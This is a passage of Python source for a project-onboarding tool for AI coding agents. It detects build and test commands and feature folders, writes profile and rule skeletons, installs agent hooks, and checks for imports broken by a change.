    return {k: v for k, v in scripts.items() if isinstance(k, str) and isinstance(v, str)}


def _package_dependencies(project: Path) -> set[str]:
    try:
        data = json.loads((project / "package.json").read_text(encoding="utf-8"))
    except (OSError, ValueError):
        return set()
    groups = (data.get("dependencies"), data.get("devDependencies")) if isinstance(data, dict) else ()
    return {name for group in groups if isinstance(group, dict) for name in group}


def script_invocation(manager: str, name: str) -> str:
    if manager == "npm":
        return "npm test" if name == "test" else f"npm run {name}"
    if manager == "yarn":
        return f"yarn {name}"
    if manager == "pnpm":
        return "pnpm test" if name == "test" else f"pnpm run {name}"
    return f"bun run {name}"


def missing_package_scripts(project: Path, commands: list[str]) -> list[dict[str, str]]:
    """Profile commands that invoke a package.json script which does not exist."""
    scripts = package_scripts(project)
    missing: list[dict[str, str]] = []
    for command in commands:
        for segment in split_shell_segments(command):
            tokens = _segment_tokens(segment)
            if not tokens:
                continue
            manager = Path(tokens[0]).name.lower()
            if manager not in PACKAGE_MANAGERS:
                continue
            name = _package_script_name(manager, tokens[1:])
            if not name:
                continue
            if scripts is None:
                missing.append({"command": command, "script": name, "reason": "no package.json"})
            elif name not in scripts:
                missing.append({"command": command, "script": name, "reason": "script not defined in package.json"})
    return missing


def _detect_validation_commands(project: Path, all_files: list[str]) -> tuple[list[str], list[str], list[str], list[str]]:
    """Return (stacks, quick, full, notes). Only commands that can actually run."""
    stacks: list[str] = []
    quick: list[str] = []
    full: list[str] = []
    notes: list[str] = []

    scripts = package_scripts(project)
    if scripts is not None:
        is_ts = any(f.endswith((".ts", ".tsx")) for f in all_files)
        dependencies = _package_dependencies(project)
        stacks.extend(name for name in ("expo", "react-native") if name in dependencies)
        stacks.append("typescript" if is_ts else "javascript")
        manager = detect_package_manager(project)
        quick_name = next((n for n in ("typecheck", "type-check", "tsc", "lint") if n in scripts), None)
        if quick_name is None and "test" in scripts:
            quick_name = "test"
        if quick_name:
            quick.append(script_invocation(manager, quick_name))
        for name in ("test", "lint", "typecheck", "type-check"):
            if name in scripts:
                full.append(script_invocation(manager, name))
        if not quick_name:
            notes.append("package.json defines no test/lint/typecheck script; add validation commands to the profile manually.")

    pyproject = project / "pyproject.toml"
    if pyproject.is_file() or (project / "requirements.txt").is_file() or (project / "setup.py").is_file():
        stacks.append("python")
        pyproject_text = pyproject.read_text(encoding="utf-8", errors="replace") if pyproject.is_file() else ""
        has_tests = (
            (project / "tests").is_dir() or (project / "test").is_dir()
            or (project / "pytest.ini").is_file() or (project / "conftest.py").is_file()
            or "[tool.pytest" in pyproject_text
        )
        if has_tests:
            quick.append("python3 -m pytest -q")
            full.append("python3 -m pytest")
        if "[tool.ruff" in pyproject_text or (project / "ruff.toml").is_file() or (project / ".ruff.toml").is_file():
            full.append("ruff check .")
        if not has_tests:
            notes.append("No Python test suite detected; add validation commands to the profile manually.")

    pubspec = project / "pubspec.yaml"
    flutter = False
    if pubspec.is_file():
        text = pubspec.read_text(encoding="utf-8", errors="replace")
        flutter = bool(re.search(r"^\s+sdk:\s*['\"]?flutter\b|^flutter:", text, re.MULTILINE))
        tool = "flutter" if flutter else "dart"
        stacks.append(tool)
        quick.append(f"{tool} analyze")
        if any(f.startswith("test/") and f.endswith("_test.dart") for f in all_files):
            full.append(f"{tool} test")
        full.append(f"{tool} analyze")

    if (project / "Cargo.toml").is_file():
        stacks.append("rust")
        quick.append("cargo check")
        full.append("cargo test")
    if (project / "go.mod").is_file():
        stacks.append("go")
        quick.append("go vet ./...")
        full.append("go test ./...")

    has_xcode = any(
        part.endswith((".xcodeproj", ".xcworkspace"))
        for f in all_files for part in f.split("/")
    )
    if (project / "Package.swift").is_file():
        stacks.append("swift")
        quick.append("swift test")
    elif has_xcode and not flutter:  # Flutter generates its Xcode project
        stacks.append("swift")
        notes.append("Xcode project detected; add an `xcodebuild test -scheme <Scheme> ...` command to the profile manually.")

    gradle_markers = ("build.gradle", "build.gradle.kts", "settings.gradle", "settings.gradle.kts")
    if any((project / marker).is_file() for marker in gradle_markers):
        stacks.append("jvm")
        runner = "./gradlew" if (project / "gradlew").is_file() else "gradle"
        quick.append(f"{runner} test")
        full.append(f"{runner} check")

    if not stacks:
        stacks.append("generic")
        notes.append("No known build system detected; add validation commands to the profile manually.")
    return stacks, list(dict.fromkeys(quick)), list(dict.fromkeys(full)), notes


# Folders whose subfolders are the features (`src/auth`), not features themselves.
FEATURE_CONTAINERS = {
    "src", "lib", "app", "apps", "packages", "services", "modules", "internal", "cmd", "pkg", "Sources",
}
APPLE_SUFFIXES = (".swift", ".m", ".mm", ".h")


def source_files(files: list[str]) -> list[str]:
    """Application code: known languages, without tests, tooling and assets."""
    return [
        path for path in files
        if infer_role(path) == "source" and PurePosixPath(path).suffix.lower() in LANGUAGE_BY_SUFFIX
    ]


# `app/src/main/java/com/example/shop/pay/Pay.kt`: module, source set, language, the rest.
JVM_SOURCE = re.compile(r"^(?:(.+?)/)?src/([^/]+)/(java|kotlin)/(.+)$")


def _jvm_features(all_files: list[str]) -> tuple[list[tuple[str, str]], set[str]]:
    """Features of Gradle and Maven modules, and the files they account for.

    Every file of such a module lies below `src/<set>/java/<package>`, so the
    folders that tell features apart start where the package names diverge. The
    module with most of the code is split there; any other module is one feature.
    """
    modules: dict[str, list[tuple[str, list[str]]]] = {}
    if not {"package.json", "pubspec.yaml"} & set(all_files):  # there `android/` is only the shell
        for path in source_files(all_files):
            match = JVM_SOURCE.match(path)
            if match:
                modules.setdefault(match[1] or "", []).append((path, match[4].split("/")))
    names = [module.rsplit("/", 1)[-1] for module in modules]
    total = sum(len(entries) for entries in modules.values())
    found: list[tuple[str, str]] = []
    covered: set[str] = set()
    for module, entries in modules.items():
        short = module.rsplit("/", 1)[-1] or "app"
        name = short if names.count(short) < 2 else module
        root = f"{module}/src/" if module else "src/"
        own_files = [path for path in all_files if path.startswith(root)]
        covered.update(own_files)
        packages = [parts[:-1] for _path, parts in entries]
        shared = len(os.path.commonprefix(packages))
        folders = {package[shared] for package in packages if len(package) > shared}
        if len(folders) < 2 or len(entries) * 2 <= total:
            found.append((name, f"{glob.escape(root)}**"))
            continue
        for path in own_files:
            match = JVM_SOURCE.match(path)
            parts = match[4].split("/") if match else []
            if match and len(parts) > shared + 1 and parts[:shared] == packages[0][:shared] and parts[shared] in folders:
                folder = path[:-len(match[4])] + "/".join(parts[:shared + 1])
                found.append((parts[shared], f"{glob.escape(folder)}/**"))
            elif match:
                found.append((name, glob.escape(path)))
            else:  # manifest and resources
                beside = path[len(root):].split("/")
                trigger = glob.escape(root + "/".join(beside[:2])) + ("/**" if len(beside) > 2 else "")
                found.append((name, trigger))
    return found, covered


def detect_features(all_files: list[str]) -> list[dict[str, Any]]:
    """Propose features from the folders that really hold source code.

    `src/auth` and `lib/auth` are one feature; `src/index.ts` is a file, not a
    feature. A root folder outside the usual containers (`components/` in an Expo
    project) is a feature itself, except the main folder of an Xcode application,
    which is a container like `src`. Gradle and Maven modules are described at
    `_jvm_features`. Without any folder, one `core` feature covers the languages
    found.
    """
    jvm, covered = _jvm_features(all_files)
    all_files = [path for path in all_files if path not in covered]
    sources = source_files(all_files)
    by_root: dict[str, list[list[str]]] = {}
    for path in sources:
        parts = path.split("/")
        if len(parts) > 1:
            by_root.setdefault(parts[0], []).append(parts)

    triggers_by_id: dict[str, set[str]] = {}

    def add(name: str, trigger: str) -> None:
        feature_id = _feature_identifier(name)
        if feature_id:
            triggers_by_id.setdefault(feature_id, set()).add(trigger)

    for name, trigger in jvm:
        add(name, trigger)
    # Every subfolder of a container counts, also one that holds only data.
    for path in all_files:
        parts = path.split("/")
        if len(parts) >= 3 and parts[0] in FEATURE_CONTAINERS and parts[0] in by_root:
            add(parts[1], f"{glob.escape(parts[0])}/{glob.escape(parts[1])}/**")
    for root, entries in by_root.items():
        if root in FEATURE_CONTAINERS:
            continue
        folders = {parts[1] for parts in entries if len(parts) > 2}
        apple = sum(parts[-1].endswith(APPLE_SUFFIXES) for parts in entries)
        if apple * 2 > len(entries) and len(folders) > 1 and root != "ios":
            for folder in folders:
                add(folder, f"{glob.escape(root)}/{glob.escape(folder)}/**")
            for parts in entries:
                if len(parts) == 2:
                    add(root, glob.escape("/".join(parts)))
        else:
            add(root, f"{glob.escape(root)}/**")

    if not triggers_by_id:
        suffixes = sorted({PurePosixPath(path).suffix for path in sources})
        triggers_by_id["core"] = (
            {f"*{suffix}" for suffix in suffixes} if suffixes
            else {"src/**", "lib/**", "**/*.py", "**/*.ts", "**/*.js"}
        )
    return [
        {
            "id": feature_id,
            "triggers": sorted(triggers),
            "references": [f".app-context/features/{feature_id}.md"],
        }
        for feature_id, triggers in sorted(triggers_by_id.items())
    ]


def feature_coverage(all_files: list[str], profile: dict[str, Any]) -> dict[str, Any]:
    """How much of the application's own source belongs to a feature."""
    sources = source_files(all_files)
    patterns = [pattern for feature in profile["features"] for pattern in feature["triggers"]]
    unmapped = [path for path in sources if not any(path_matches(path, pattern) for pattern in patterns)]
    coverage = {
        "source_files": len(sources),
        "in_a_feature": len(sources) - len(unmapped),
        "not_in_a_feature": unmapped[:10],
        "not_in_a_feature_truncated": len(unmapped) > 10,
    }
    if len(sources) >= WIDE_FEATURE_FILES:
        for feature in profile["features"]:
            owned = sum(any(path_matches(path, pattern) for pattern in feature["triggers"]) for path in sources)
            if owned * 10 >= len(sources) * 9:
                coverage["one_feature_covers_most"] = feature["id"]
                break
    return coverage


def files_without_feature(
    all_files: list[str], profile: dict[str, Any], map_data: dict[str, Any] | None = None
) -> dict[str, str | None]:
    """Source files no trigger matches, each with the feature it most likely belongs to.

    The files around it decide when they all belong to one feature. In a folder
    shared by several (`src/screens`) the features it exchanges imports with decide.
    """
    owners = {
        path: [f["id"] for f in profile["features"] if any(path_matches(path, p) for p in f["triggers"])]
        for path in source_files(all_files)
    }
    in_folder: dict[str, dict[str, int]] = {}
    for path, features in owners.items():
        for folder in PurePosixPath(path).parents:
            for feature in features if folder.name else []:
                counts = in_folder.setdefault(folder.as_posix(), {})
                counts[feature] = counts.get(feature, 0) + 1
    found: dict[str, str | None] = {path: None for path, features in owners.items() if not features}
    linked: dict[str, dict[str, int]] = {path: {} for path in found}
    for edge in (map_data or {}).get("edges", []):
        if edge.get("kind") == "imports" and edge.get("resolved"):
            ends = (edge["path"], edge["to"].split(":", 1)[1])
            for path, other in (ends, ends[::-1]):
                for feature in owners.get(other, []) if path in linked else []:
                    linked[path][feature] = linked[path].get(feature, 0) + 1
    for path in found:
        folders = (folder.as_posix() for folder in PurePosixPath(path).parents)
        near = next((in_folder[folder] for folder in folders if folder in in_folder), {})
        if len(near) != 1:
            near = linked[path] or near
        found[path] = max(sorted(near), key=lambda feature: near[feature]) if near else None
    return found


def triggers_without_file(project: Path, all_files: list[str], profile: dict[str, Any]) -> dict[str, list[str]]:
    """Trigger -> features that list it, for triggers no file of the project matches.

    A plain path or a whole folder (`.claude/**`) that exists counts as found, since git may ignore it.
    """
    def is_there(pattern: str) -> bool:
        path = re.sub(r"/\*\*?$", "", pattern)
        return not any(char in path for char in "*?[") and os.path.lexists(project / path)

    listed: dict[str, list[str]] = {}
    for feature in profile["features"]:
        for pattern in dict.fromkeys(feature["triggers"]):
            listed.setdefault(pattern, []).append(feature["id"])
    return {
        pattern: features for pattern, features in listed.items()
        if not any(path_matches(path, pattern) for path in all_files)
        and not is_there(pattern)
    }


def describe_files_without_feature(found: dict[str, str | None]) -> str:
    return ", ".join(
        path + (f" (closest feature: {feature})" if feature else "")
        for path, feature in list(found.items())[:ISSUE_LIST_LIMIT]
    ) + _more(len(found))


def _new_files_without_feature(
    project: Path, delta_files: list[str], profile: dict[str, Any],
    map_data: dict[str, Any] | None, baseline: dict[str, Any] | None,
) -> dict[str, str | None]:
    """The files this change added that no feature will ever notice. Raises when git cannot tell.

    Files that were already there are left to `doctor`: naming them at every
    edit would say the same thing for weeks.
    """
    patterns = [pattern for feature in profile["features"] for pattern in feature["triggers"]]
    unmapped = {
        path for path in source_files(delta_files)
        if not any(path_matches(path, pattern) for pattern in patterns)
        and ".config." not in path and not path.endswith(".d.ts") and (project / path).is_file()
    }
    if not unmapped:
        return {}
    committed = _committed_files(project, baseline.get("commit") if baseline else _head_commit(project))
    known = {*committed, *(baseline or {}).get("untracked", []), *(baseline or {}).get("dirty_tracked", [])}
    if not unmapped - known:
        return {}
    found = files_without_feature(repository_files(project)[0], profile, map_data)
    return {path: feature for path, feature in found.items() if path in unmapped - known}


def _coverage_notes(all_files: list[str], coverage: dict[str, Any]) -> list[str]:
    total, mapped = coverage["source_files"], coverage["in_a_feature"]
    if not total:
        return ["No source files in a known language were found; list your folders in the profile's triggers."]
    notes = [f"{mapped} of {total} source files belong to a feature."]
    if "one_feature_covers_most" in coverage:
        notes.append(
            f"The feature `{coverage['one_feature_covers_most']}` covers nearly all of them, so almost every change "
            "selects the same notes. Split it in the profile by the folders that matter."
        )
    if mapped < total:
        notes[0] += " Add triggers for the others (see `coverage`); until then a change to one of them is reported as unmapped."
    languages: dict[str, int] = {}
    for path in source_files(all_files):
        language = LANGUAGE_BY_SUFFIX[PurePosixPath(path).suffix.lower()]
        languages[language] = languages.get(language, 0) + 1
    linked = {"python", "javascript", "javascript-react", "typescript", "typescript-react"}
    if sum(count for language, count in languages.items() if language not in linked) * 2 > total:
        main = max(languages, key=lambda language: languages[language])
        notes.append(
            f"Most of the code is {main}. Links between files are followed only for TypeScript, JavaScript and "
            "Python, so features that use a changed file are not found here; changes are matched by folder."
        )
    return notes


# What bootstrap leaves in a rule file until a person writes the real rule.
RULE_TODO = "TODO (Context Guardian):"
# The filler earlier versions wrote there instead.
GENERIC_RULE_LINES = {
    "1. Maintain backwards-compatible data models and serialization.",
    "2. Ensure all external API and state mutations are validated and error-handled.",
    "3. Keep automated test suites passing before finishing tasks.",
    "- Keep feature contracts clean and modular.",
}


def _rule_todo(example: str) -> str:
    return (
        f"{RULE_TODO} no rule is written here yet. Replace this line with one or two rules "
        f'that no change may break, for example "{example}"\n'
    )


def unwritten_rule_files(project: Path, profile: dict[str, Any]) -> list[str]:
    """Rule files and feature notes that still say nothing about this application."""
    unwritten = []
    for relative in sorted(_profile_context_paths(profile)):
        path = project / relative
        if not path.is_file():
            continue
        lines = (line.strip() for line in path.read_text(encoding="utf-8", errors="replace").splitlines())
        if all(
            not line or line in GENERIC_RULE_LINES or line.startswith(("#", "Scope: `", RULE_TODO))
            for line in lines
        ):
            unwritten.append(relative)
    return unwritten


def bootstrap_project(
    project: Path,
    *,
    app_id: str | None = None,
    display_name: str | None = None,
    setup_hooks: bool = True,
    agents: list[str] | None = None,
    dry_run: bool = False,
) -> dict[str, Any]:
    """Onboard an application. `agents` limits the integration files, `dry_run` writes nothing."""
    project = project.expanduser().resolve()
    if _is_home_or_above(project):
        # `~/.claude/settings.json` is the user's own configuration: hooks there run in every project.
        raise ProfileError(f"{project} is your home folder or contains it; go to the application's folder first")
    all_files, _ = repository_files(project)
    runtimes = [runtime for runtime in HOOK_RUNTIMES if not agents or runtime in agents]
    instructions = not agents or any(agent not in HOOK_RUNTIMES for agent in agents)

    def integrate(dry_run: bool) -> list[dict[str, Any]]:
        done = [merge_gitignore(project, dry_run=dry_run)]
        if setup_hooks:
            done.extend(install_runtime_hooks(project, runtimes=runtimes, dry_run=dry_run))
            if instructions:
                done.append(merge_codex_instructions(project, dry_run=dry_run))
        return done

    # A file that cannot be merged stops here, before anything is written.
    actions = integrate(True)

    detected_stacks, quick_commands, full_commands, notes = _detect_validation_commands(project, all_files)

    derived_app_id = _sanitize_identifier(app_id or project.name, "app")
    derived_display_name = (
        display_name or project.name.replace("-", " ").replace("_", " ").title()
    )

    features = detect_features(all_files)

    profile_path = project_write_path(project, PROFILE_RELATIVE_PATH)
    profile_created = not profile_path.is_file()
    new_files: dict[str, str] = {}
    if profile_created:
        profile_content = {
            "schema_version": 1,
            "app_id": derived_app_id,
            "display_name": derived_display_name,
            "stacks": detected_stacks,
            "global_invariants": [".app-context/invariants/product.md"],
            "commands": {
                "quick": quick_commands,
                "full": full_commands,
            },
            "features": features,
        }
        validate_profile(profile_content)
        new_files[PROFILE_RELATIVE_PATH.as_posix()] = (
            json.dumps(profile_content, ensure_ascii=False, indent=2) + "\n"
        )
        new_files[".app-context/invariants/product.md"] = (
            f"# {derived_display_name} Core Product Invariants\n\n"
            + _rule_todo("A purchase is charged once, even when the payment screen is opened twice.")
        )
        # Feature skeletons only accompany a profile created here. An existing
        # profile is curated; inventing docs for directories it does not list
        # would contradict it.
        for feat in features:
            new_files[f".app-context/features/{feat['id']}.md"] = (
                f"# Feature: {feat['id'].replace('-', ' ').title()}\n\n"
                f"Scope: `{', '.join(feat['triggers'])}`\n\n"
                "## Invariants\n\n"
                + _rule_todo("Signing out deletes the stored session.")
            )
    else:
        notes.append("Existing profile kept unchanged; detected commands and features were not applied.")

    created: list[dict[str, Any]] = []
    for relative, text in new_files.items():
        path = project_write_path(project, Path(relative))
        if path.is_file():
            continue
        _write_text_if_changed(path, text, None, dry_run)
        created.append({"target": relative, "change": "create"})

    coverage: dict[str, Any] | None = None
    try:
        profile = profile_content if profile_created else load_profile(project)
        coverage = feature_coverage(all_files, profile)
        notes.extend(_coverage_notes(all_files, coverage))
        unwritten = [] if dry_run else unwritten_rule_files(project, profile)
        if unwritten:
            notes.append(
                f"{len(unwritten)} rule file(s) hold no rule yet: {', '.join(unwritten[:ISSUE_LIST_LIMIT])}"
                f"{_more(len(unwritten))}. Until you write one or two rules in each, agents are only told which "
                f"files belong together. `{CLI_COMMAND} doctor` lists the ones still empty."
            )
    except ProfileError as exc:
        notes.append(f"The existing profile is not valid: {exc}")

    if not dry_run:
        actions = integrate(False)
    installed_hooks: list[str] = []
    if setup_hooks and not dry_run:
        installed_hooks = [*runtimes, *(["codex-instructions"] if instructions else [])]

    # The map is built last so the files written above do not make it stale on
    # the very first task.
    map_dest = project_write_path(project, MAP_RELATIVE_PATH)
    map_change = "update" if map_dest.is_file() else "create"
    if not dry_run:
        write_application_map(project, build_application_map(project))

    return {
        "status": "ok",
        "project": str(project),
        "dry_run": dry_run,
        "app_id": derived_app_id,
        "display_name": derived_display_name,
        "profile": str(profile_path),
        "profile_created": profile_created and not dry_run,
        "map": str(map_dest),
        "detected_stacks": detected_stacks,
        "features_count": len(features),
        "coverage": coverage,
        "hooks_installed": installed_hooks,
        "actions": [*created, *actions, {"target": str(MAP_RELATIVE_PATH), "change": map_change}],
        "notes": notes,
    }


def broken_skill_links(project: Path) -> list[Path]:
    """Links to this skill inside a project (`.claude/skills/context-guardian`) that lead nowhere."""
    links = (folder / CLI_COMMAND for folder in sorted(project.glob(".*/skills")))
    return [link for link in links if link.is_symlink() and not link.exists()]


def upgrade_project(
    project: Path,
    *,
    dry_run: bool = False,
    refresh_map: bool = True,
) -> dict[str, Any]:
    """Bring an onboarded project's Context Guardian files up to this version.

    Changes only Context Guardian-managed material: hook handlers, the AGENTS.md
    block, the .gitignore block and the generated map. Curated files (profile,
    invariants, feature docs) are never edited; problems in them are reported.
    Integrations are refreshed only where they were installed before. Handlers
    from older versions, which ran the connector script by absolute path, are
    replaced with the `context-guardian hook` command.
    """
    project = project.expanduser().resolve()
    if not (project / PROFILE_RELATIVE_PATH).is_file():
        return {
            "status": "not-onboarded",
            "project": str(project),
            "error": f"{project} has no Context Guardian profile, so there is nothing to upgrade. "
                     f"To set it up, run: {engine_command('bootstrap', project)}",
        }

    findings: list[dict[str, Any]] = []
    profile: dict[str, Any] | None = None
    try:
        profile = load_profile(project)
    except ProfileError as exc:
        findings.append({"code": "invalid-profile", "message": str(exc)})

    def integrate(dry_run: bool) -> list[dict[str, Any]]:
        return [
            *install_runtime_hooks(project, only_existing=True, dry_run=dry_run),
            merge_codex_instructions(project, only_existing=True, dry_run=dry_run),
            merge_gitignore(project, dry_run=dry_run),
        ]

    # A file that cannot be merged stops here, before anything is written.
    actions = integrate(True)
    if not dry_run:
        actions = integrate(False)

    map_file = project / MAP_RELATIVE_PATH
    if not refresh_map:
        actions.append({"target": str(MAP_RELATIVE_PATH), "change": "skipped"})
    elif not map_file.is_file():
        if not dry_run:
            write_application_map(project, build_application_map(project))
        actions.append({"target": str(MAP_RELATIVE_PATH), "change": "create"})
    else:
        try:
            existing_map = load_application_map(project, MAP_RELATIVE_PATH)
            freshness = check_map_freshness(project, existing_map)
            if freshness["is_fresh"]:
                actions.append({"target": str(MAP_RELATIVE_PATH), "change": "unchanged"})
            else:
                if not dry_run:
                    write_application_map(project, refresh_application_map(project, existing_map))
                actions.append({"target": str(MAP_RELATIVE_PATH), "change": "update", "reasons": freshness["stale_reasons"]})
        except MapError as exc:
            if not dry_run:
                write_application_map(project, build_application_map(project))
            actions.append({"target": str(MAP_RELATIVE_PATH), "change": "rebuild", "reason": str(exc)})

    if profile is not None:
        commands: list[str] = []
        cmd_block = profile.get("commands") if isinstance(profile.get("commands"), dict) else {}
        commands.extend(cmd_block.get("quick", []))
        commands.extend(cmd_block.get("full", []))
        for feature in profile.get("features", []):
            commands.extend(feature.get("validation", []))
        for item in missing_package_scripts(project, list(dict.fromkeys(commands))):
            findings.append({"code": "missing-package-script", **item})
        for command in dict.fromkeys(commands):
            safety = command_safety(command, profile, project)
            if safety["tier"] != "safe":
                findings.append({"code": f"command-{safety['tier']}", "command": command, "reasons": safety["reasons"]})
        inside, outside = split_by_location(project, referenced_files(profile))
        for ref in outside:
            findings.append({
                "code": "reference-outside-project", "path": ref,
                "action": "Agents are not told to read it. Move the file into the project and correct the path in "
                          ".app-context/profile.json.",
            })
        for ref in inside:
            if not (project / ref).is_file():
                findings.append({"code": "missing-reference-file", "path": ref})

    local_state = [entry.rstrip("/") for entry in GITIGNORE_ENTRIES]
    tracked_state = git_output(project, ["ls-files", "--", *local_state])
    if tracked_state:
        findings.append(
            {
                "code": "runtime-state-tracked-by-git",
                "count": len(tracked_state),
                "action": f"git rm -r --cached --ignore-unmatch {' '.join(local_state)}",
            }
        )

    for link in broken_skill_links(project):
        findings.append({
            "code": "broken-skill-link", "path": link.relative_to(project).as_posix(),
            "action": "Delete this link; its target no longer exists.",
        })

    changes = [a for a in actions if a.get("change") not in ("unchanged", "not-installed", "skipped")]
    return {
        "status": "ok",
        "project": str(project),
        "dry_run": dry_run,
        "changes_pending" if dry_run else "changes_applied": len(changes),
        "actions": actions,
        "findings": findings,
    }


def _impact_examples(
    traversal: dict[str, Any], feature_node_id: str, seeds: set[str]
) -> list[dict[str, str]]:
    """Which files of an affected feature use which changed file (up to three)."""
    nodes, reasons = traversal["nodes"], traversal["reasons"]
    examples: list[dict[str, str]] = []
    for reason in reasons[feature_node_id]:
        current = reason["from"]
        using = nodes[current].get("path")
        while current not in seeds:
            current = reasons[current][0]["from"]
        changed = nodes[current].get("path")
        example = {"file": using, "changed": changed}
        if using and changed and using != changed and example not in examples:
            examples.append(example)
    return examples[:3]


def previous_map_slice(
    before: dict[str, Any], after: dict[str, Any], delta_files: list[str]
) -> dict[str, Any]:
    """What the refreshed map no longer knows about the changed files.

    A deleted or moved file, and a function removed from a file, are gone from
    the new map together with the links to them, exactly when it matters who
    used them. This keeps those links, only from files whose content is the same
    in both maps: a user that was edited too is part of the change itself.
    """
    delta = set(delta_files)
    known = {node["id"] for node in after["nodes"]}
    content_after = {
        node["path"]: node.get("content_sha256") for node in after["nodes"] if node.get("kind") == "file"
    }
    unchanged = {
        node["path"] for node in before["nodes"]
        if node.get("kind") == "file" and content_after.get(node["path"]) == node.get("content_sha256")
    }
    nodes = [
        {key: node[key] for key in ("id", "kind", "path", "name") if key in node}
        for node in before["nodes"]
        if node.get("path") in delta and node["id"] not in known
    ]
    removed = {node["id"] for node in nodes}
    edges = [
        {key: edge[key] for key in ("kind", "from", "to", "path", "line") if key in edge}
        for edge in before["edges"]
        if edge.get("kind") in ("imports", "calls") and edge.get("to") in removed
        and edge.get("path") in unchanged and edge.get("from") in known
    ]
    used = {edge["to"] for edge in edges}
    return {"nodes": [node for node in nodes if node["id"] in used], "edges": edges}


def _with_carryover(map_data: dict[str, Any], carryover: dict[str, Any] | None) -> dict[str, Any]:
    if not carryover or not carryover.get("nodes"):
        return map_data
    known = {node["id"] for node in map_data["nodes"]}
    return {
        **map_data,
        "nodes": map_data["nodes"] + [n for n in carryover["nodes"] if n["id"] not in known],
        "edges": map_data["edges"] + carryover["edges"],
    }


def _unresolved_imports(map_data: dict[str, Any]) -> dict[tuple[str, str], int]:
    return {
        (gap["path"], gap["specifier"]): gap.get("line", 0)
        for gap in map_data.get("coverage_gaps", [])
        if gap.get("code") == "unresolved-local-import"
    }


JS_MODULE_FILE = re.compile(
    r"^(\.(ios|android|native|web|macos|windows|electron|d))?"
    r"\.(ts|tsx|js|jsx|mjs|cjs|mts|cts|json|vue|svelte)$"
)


def _python_import_roots(importer: str) -> list[str]:
    """Folders an absolute import is looked up in: those above the file, and their `src`."""
    folders = [parent.as_posix() for parent in PurePosixPath(importer).parents]
    return [posixpath.normpath(posixpath.join(folder, sub)) for folder in folders for sub in ("", "src")]


def _import_target_exists(project: Path, importer: str, specifier: str) -> bool:
    """Whether a local import that the map cannot resolve has a target on disk.

    The map resolver is stricter than real bundlers (platform files, `.js`
    written for a `.ts` file, scaled images, git-ignored output), so its gaps are
    checked against the directory before anyone is told an import is broken.
    """
    parent = PurePosixPath(importer).parent.as_posix()
    if importer.endswith(".py"):
        module = specifier.lstrip(".")
        for _ in range(len(specifier) - len(module) - 1):
            parent = posixpath.dirname(parent)
        module_path = module.replace(".", "/")
        for folder in [parent] if specifier.startswith(".") else _python_import_roots(importer):
            target = project / folder / module_path
            if target.is_dir() or any(
                target.with_name(target.name + ext).exists() for ext in (".py", ".pyi", ".so", ".pyd")
            ):
                return True
        return False
    if not specifier.startswith("."):
        bases, _local = ImportAliases(project).lookup(importer, specifier)
        # Without a declared alias there is nothing to compare with.
        return not bases or any(_import_target_exists(project, "index.js", f"./{base}") for base in bases)
    base = posixpath.normpath(posixpath.join(parent, re.split(r"[?#]", specifier, maxsplit=1)[0]))
    if base.startswith("../"):
        return True  # outside the project; not ours to judge
    target = project / base
    if target.is_file() or (target / "package.json").is_file():
        return True
    try:
        if target.is_dir() and any(
            name.startswith("index") and JS_MODULE_FILE.match(name[len("index"):]) for name in os.listdir(target)
        ):
            return True
        siblings = os.listdir(target.parent)
    except OSError:
        return False
    names = {target.name}
    if target.suffix in (".js", ".jsx", ".mjs", ".cjs"):
        names.add(target.stem)
    return any(
        (sibling.startswith(name) and JS_MODULE_FILE.match(sibling[len(name):]))
        or (target.suffix and sibling.startswith(target.stem + "@") and sibling.endswith(target.suffix))
        for sibling in siblings for name in names
    )


def imports_of_deleted_files(
    project: Path, map_data: dict[str, Any], delta_files: list[str]
) -> list[dict[str, str]]:
    """Imports that would lead to a file this change deleted, if it were still there.

    `newly_broken_imports` compares two maps. It sees nothing when the map was built
    after the change: in a fresh clone, by `build-map`, or by another session's `finish`.
    """
    deleted = {path for path in delta_files if not (project / path).exists()}
    if not deleted:
        return []
    files = ProjectFiles(deleted | {node["path"] for node in map_data["nodes"] if node.get("kind") == "file"})
    aliases = ImportAliases(project)
    found: dict[tuple[str, str], int] = {}
    for edge in map_data["edges"]:
        if edge.get("kind") != "imports":
            continue
        importer, language = edge["path"], edge.get("language", "")
        names = [] if edge.get("resolved") else [edge["specifier"]]
        if language == "python":  # `from src.pay import core` finds the package without `core`
            names += [name for name, _binding in _python_member_names(edge)]
        for name in names:
            if (importer, name) not in found and any(
                target in deleted and _is_surely_local({"path": importer, "specifier": name, "to": f"file:{target}"})
                for target in resolve_import_targets(importer, name, language, files, aliases)
            ):
                found[(importer, name)] = edge.get("line", 0)
    return [
        {"file": importer, "import": name, "line": line}
        for (importer, name), line in sorted(found.items()) if _import_is_broken(project, importer, name, line)
    ]


def newly_broken_imports(
    project: Path, before: dict[str, Any], after: dict[str, Any], delta_files: list[str]
) -> list[dict[str, str]]:
    """Imports that this change left without a target.

    `before` and `after` are the same map when automatic refresh is off; the
    links it still has to deleted files are used then.
    """
    delta = set(delta_files)
    # Imports that led to a file this change touched, whatever way they are written.
    candidates = {
        (edge["path"], edge["specifier"]): 0
        for edge in before["edges"]
        if edge.get("kind") == "imports" and edge.get("resolved")
        and edge["to"].split(":", 1)[1] in delta and _is_surely_local(edge)
    }
    if after is not before:
        unresolved: dict[tuple[str, str], int] = {}
        for edge in after["edges"]:
            if edge.get("kind") != "imports":
                continue
            if edge.get("resolved"):
                candidates.pop((edge["path"], edge["specifier"]), None)
                continue
            for name in [edge["specifier"], *(name for name, _binding in _python_member_names(edge))]:
                unresolved[(edge["path"], name)] = edge.get("line", 0)
        candidates = {key: unresolved.get(key, 0) for key in candidates}
        old_gaps = _unresolved_imports(before)
        candidates.update(
            (key, line) for key, line in _unresolved_imports(after).items()
            if key not in old_gaps and key[0] in delta
        )
    broken = []
    for (importer, specifier), line in sorted(candidates.items()):
        if _import_is_broken(project, importer, specifier, line):
            broken.append({"file": importer, "import": specifier, "line": line})
    return broken


def _is_surely_local(edge: dict[str, Any]) -> bool:
    """False for an absolute Python name that may as well be an installed or standard package."""
    specifier = edge["specifier"]
    if not edge["path"].endswith(".py") or specifier.startswith("."):
        return True
    if specifier.split(".", 1)[0] in getattr(sys, "stdlib_module_names", ()):
        return False
    module = specifier.replace(".", "/")
    target = edge["to"].split(":", 1)[1]
    return any(
        target in (posixpath.normpath(f"{root}/{module}.py"), posixpath.normpath(f"{root}/{module}/__init__.py"))
        for root in _python_import_roots(edge["path"])
    )


def _python_import_is_broken(project: Path, importer: str, text: str, specifier: str) -> bool:
    edges = extract_imports(text, "python", importer)
    if any(edge["specifier"] == specifier for edge in edges):
        return not _import_target_exists(project, importer, specifier)
